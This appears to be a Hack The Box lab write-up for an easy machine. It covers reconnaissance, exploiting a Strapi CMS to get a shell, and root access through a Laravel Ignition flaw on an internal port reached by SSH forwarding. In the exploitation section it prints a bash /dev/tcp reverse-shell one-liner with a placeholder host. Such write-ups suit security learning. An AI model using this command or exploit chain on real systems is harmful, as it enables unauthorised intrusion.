Platform : Hackthebox
Level: Easy

Reconnaissance: A quick rustscan shows two open ports on 22 and 80![[2023-10-30_14-10.png]]

Scanning : 

The nmap scan showed ssh and http and the os is running linux.
looking at the nmap scan, we see the http-title a hostname, i will add that to my host file![[2023-10-30_14-40.png]]

Enumeration : 

A quick visit to the site showed a static page with absolutely no functionalities, did alot of enumeration.
![[2023-10-30_14-45.png]]
 also performed a directory bruteforce but most were giving 403s forbidden
![[2023-10-30_14-49.png]]

viewing the source code, i see some linked files, i saw some javascript files, 
tried reading but they are so chunked.
![[2023-10-30_14-47.png]]
i used a js beautify website to make it pretty and read the source, towards the end of the source was a subdomain/vhost disclosed.
![[2023-10-30_14-48.png]]
i will add that to my hosts file.
![[2023-10-30_14-51.png]]

Visiting it shows a page with the welcome title.![[2023-10-30_14-52.png]]

Performed a directory bruteforce and got quite few directories.![[2023-10-30_14-54.png]]

Visiting the admin directory was a login portal which i have no credentials to access talkess of a username to perform a bruteforce attack. 

Checking wappalyzer shows it using a cms called strapi but no version information.![[2023-10-30_14-57.png]]

Did some research and found some exploits and vulnerabilities.
![[2023-10-30_14-58.png]]

First one might interest us, let's give it a try shall we? 

Exploitation :

After copying the exploit code to my machine, i executed it as instructed and got a new credential for the admin user and also a lame shell.  ![[2023-10-30_15-10.png]]

I will try to get a reverse shell to my machine, i used this command `bash -c 'bash -i >& /dev/tcp/ip/port 0>&1'` 

which gave a reverse shell 

![[2023-10-30_15-15.png]]

Need to get some flags, listed the home directory contents and only found one user `developer`   which made me speechless because there was no strapi user directory. navigated to developer's directory and got the user flag.![[2023-10-30_15-20.png]]![[2023-10-30_15-20_1.png]]

After few searches, i was able to find the home directory for the user strapi in the opt directory.![[2023-10-30_15-24.png]]

Privilege Escalation: 
While doing some enumeration, found an open port running internally on localhost on port 8000 and 3306, but nothing really in 3306, 

![[2023-10-30_15-32.png]]
i ran curl against it and seems like it hosting a webserver. ![[2023-10-30_15-34.png]]

i decided to do some port forwarding, but socat isnt installed on the remote server, so i will have to use ssh, i will use ssh to access the target so i can do it via ssh.
![[2023-10-30_16-51.png]]
After that, i visited the site.

![[2023-10-30_16-50.png]]

After few reseach, i got this exploits which basically explains that :

`Ignition before 2.5.2, as used in Laravel and other products,
allows unauthenticated remote attackers to execute arbitrary code 
because of insecure usage of file_get_contents() and file_put_contents().
This is exploitable on sites using debug mode with Laravel before 8.4.2.`

![[2023-10-30_17-05.png]]

Well, excuse my laziness, we have root.we can try to get a reverse shell now or view the root flag like that. 
![[2023-10-30_17-45.png]]
Got a reverse shell and got the last flag!